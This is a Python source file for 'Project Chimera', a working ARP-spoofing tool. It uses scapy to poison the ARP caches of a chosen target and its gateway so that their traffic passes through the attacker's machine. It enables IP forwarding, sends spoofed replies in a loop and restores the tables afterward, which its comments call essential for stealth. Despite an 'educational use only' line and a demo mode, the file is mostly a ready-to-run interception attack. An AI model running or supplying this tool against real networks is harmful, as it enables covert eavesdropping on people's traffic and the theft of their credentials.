"""
Project Chimera - ARP Spoofing Module
======================================
Man-in-the-Middle attack via ARP cache poisoning.
Redirects network traffic between two targets through the attacker.

EDUCATIONAL USE ONLY - Only use on networks you own!
"""

import scapy.all as scapy
import time
import sys
import threading

# ==================== ARP SPOOFER ====================
class ARPSpoofer:
    """
    ARP Cache Poisoning Attack
    
    How it works:
    1. Normal: Victim -> Gateway (traffic goes directly)
    2. After attack: Victim -> Attacker -> Gateway (traffic passes through us)
    
    We send fake ARP replies telling:
    - Victim: "I am the Gateway" (attacker MAC for gateway IP)
    - Gateway: "I am the Victim" (attacker MAC for victim IP)
    """
    
    def __init__(self, target_ip, gateway_ip, interface=None):
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.interface = interface
        self.target_mac = None
        self.gateway_mac = None
        self.running = False
        self.packets_sent = 0
    
    def get_mac(self, ip):
        """Resolve IP to MAC address using ARP"""
        arp_request = scapy.ARP(pdst=ip)
        broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
        arp_request_broadcast = broadcast / arp_request
        
        answered_list = scapy.srp(arp_request_broadcast, timeout=2, verbose=False)[0]
        
        if answered_list:
            return answered_list[0][1].hwsrc
        return None
    
    def spoof(self, target_ip, spoof_ip, target_mac):
        """Send a spoofed ARP reply"""
        # op=2 means ARP reply
        # We tell target_ip that spoof_ip is at our MAC address
        packet = scapy.ARP(
            op=2,
            pdst=target_ip,
            hwdst=target_mac,
            psrc=spoof_ip
        )
        scapy.send(packet, verbose=False)
        self.packets_sent += 1
    
    def restore(self, target_ip, gateway_ip, target_mac, gateway_mac):
        """Restore original ARP tables (essential for stealth!)"""
        # Send correct ARP info multiple times to ensure restoration
        packet = scapy.ARP(
            op=2,
            pdst=target_ip,
            hwdst=target_mac,
            psrc=gateway_ip,
            hwsrc=gateway_mac
        )
        scapy.send(packet, count=4, verbose=False)
    
    def enable_ip_forwarding(self):
        """Enable IP forwarding so packets don't get dropped"""
        import os
        # Linux
        if sys.platform.startswith('linux'):
            os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
        # Windows (requires admin)
        elif sys.platform == 'win32':
            os.system("netsh interface ipv4 set interface \"Ethernet\" forwarding=enabled")
        print("[+] IP Forwarding enabled")
    
    def disable_ip_forwarding(self):
        """Disable IP forwarding on cleanup"""
        import os
        if sys.platform.startswith('linux'):
            os.system("echo 0 > /proc/sys/net/ipv4/ip_forward")
        elif sys.platform == 'win32':
            os.system("netsh interface ipv4 set interface \"Ethernet\" forwarding=disabled")
        print("[+] IP Forwarding disabled")
    
    def start(self):
        """Start the ARP spoofing attack"""
        print("=" * 60)
        print("  PROJECT CHIMERA - ARP Spoofing Attack")
        print("=" * 60)
        print(f"\n[*] Target IP: {self.target_ip}")
        print(f"[*] Gateway IP: {self.gateway_ip}")
        
        # Resolve MAC addresses
        print("\n[*] Resolving MAC addresses...")
        self.target_mac = self.get_mac(self.target_ip)
        self.gateway_mac = self.get_mac(self.gateway_ip)
        
        if not self.target_mac:
            print(f"[-] Could not resolve MAC for {self.target_ip}")
            return
        if not self.gateway_mac:
            print(f"[-] Could not resolve MAC for {self.gateway_ip}")
            return
        
        print(f"[+] Target MAC: {self.target_mac}")
        print(f"[+] Gateway MAC: {self.gateway_mac}")
        
        # Enable IP forwarding
        self.enable_ip_forwarding()
        
        # Start spoofing loop
        print("\n[*] Starting ARP spoofing... (Ctrl+C to stop)")
        self.running = True
        
        try:
            while self.running:
                # Tell target we are the gateway
                self.spoof(self.target_ip, self.gateway_ip, self.target_mac)
                # Tell gateway we are the target
                self.spoof(self.gateway_ip, self.target_ip, self.gateway_mac)
                
                sys.stdout.write(f"\r[*] Packets sent: {self.packets_sent}")
                sys.stdout.flush()
                
                time.sleep(1)  # ARP cache refresh interval
                
        except KeyboardInterrupt:
            pass
        finally:
            self.stop()
    
    def stop(self):
        """Stop attack and restore ARP tables"""
        print("\n\n[*] Stopping attack...")
        self.running = False
        
        # Restore ARP tables (CRITICAL for stealth!)
        print("[*] Restoring ARP tables...")
        self.restore(self.target_ip, self.gateway_ip, self.target_mac, self.gateway_mac)
        self.restore(self.gateway_ip, self.target_ip, self.gateway_mac, self.target_mac)
        
        # Disable IP forwarding
        self.disable_ip_forwarding()
        
        print("[+] Attack stopped. ARP tables restored.")
        print(f"[*] Total packets sent: {self.packets_sent}")


# ==================== DEMO MODE ====================
def demo_mode():
    """Demonstrate without actual attack"""
    print("=" * 60)
    print("  PROJECT CHIMERA - ARP Spoofing (DEMO MODE)")
    print("=" * 60)
    print("\n[*] This demonstrates how ARP spoofing works.")
    print("[*] No actual attack is performed.\n")
    
    print("Attack Flow:")
    print("  1. Victim (192.168.1.100) sends ARP: 'Who has 192.168.1.1?'")
    print("  2. Attacker replies: '192.168.1.1 is at AA:BB:CC:DD:EE:FF' (fake!)")
    print("  3. Victim updates ARP cache with attacker's MAC")
    print("  4. All traffic to gateway now goes to attacker")
    print()
    print("  ┌─────────┐     ┌──────────┐     ┌─────────┐")
    print("  │ Victim  │────>│ Attacker │────>│ Gateway │")
    print("  │         │<────│  (MITM)  │<────│         │")
    print("  └─────────┘     └──────────┘     └─────────┘")
    print()
    print("[*] Usage: python arp_spoof.py -t <target_ip> -g <gateway_ip>")


# ==================== MAIN ====================
if __name__ == "__main__":
    import argparse
    
    parser = argparse.ArgumentParser(description="ARP Spoofing Tool")
    parser.add_argument("-t", "--target", help="Target IP address")
    parser.add_argument("-g", "--gateway", help="Gateway IP address")
    parser.add_argument("--demo", action="store_true", help="Run in demo mode")
    args = parser.parse_args()
    
    if args.demo or not (args.target and args.gateway):
        demo_mode()
    else:
        spoofer = ARPSpoofer(args.target, args.gateway)
        spoofer.start()
